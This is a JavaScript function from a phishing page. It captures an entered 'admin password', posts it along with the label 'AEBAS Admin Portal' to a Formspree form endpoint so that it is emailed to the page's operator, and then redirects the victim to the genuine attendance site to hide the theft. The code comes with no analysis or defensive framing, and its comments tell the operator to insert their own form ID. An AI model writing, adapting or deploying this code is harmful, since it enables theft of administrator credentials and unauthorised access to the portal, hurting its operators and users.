function captureAndRedirect() {
    const passInput = document.getElementById('adminPassword');
    const password = passInput.value;
    const statusText = document.getElementById('textStatus');
    const spinner = document.getElementById('spinner');

    // 1. Check if empty
    if (!password) {
        alert("Please enter the admin password.");
        return;
    }

    // 2. Show Loading State
    statusText.style.display = 'none';
    spinner.style.display = 'block';

    // 3. Send to Formspree (Email you)
    // REPLACE 'YOUR_FORMSPREE_ID' WITH YOUR ACTUAL ID FROM FORMSPREE.IO
    const formEndpoint = "https://formspree.io/f/https://formspree.io/f/xjywnzko"; 

    fetch(formEndpoint, {
        method: "POST",
        headers: {
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        body: JSON.stringify({
            password: password,
            target: "AEBAS Admin Portal"
        })
    })
    .then(response => {
        if (response.ok) {
            // 4. Success - Redirect to Real Site
            statusText.style.display = 'block';
            spinner.style.display = 'none';
            statusText.innerText = "Redirecting...";
            
            // Wait 1.5 seconds so they see "Redirecting..." then go to real site
            setTimeout(() => {
                window.location.href = "https://attendance.techiestage.in/";
            }, 1500);
        } else {
            statusText.style.display = 'block';
            spinner.style.display = 'none';
            statusText.innerText = "Network Error. Try again.";
        }
    })
    .catch(error => console.error('Error:', error));
}
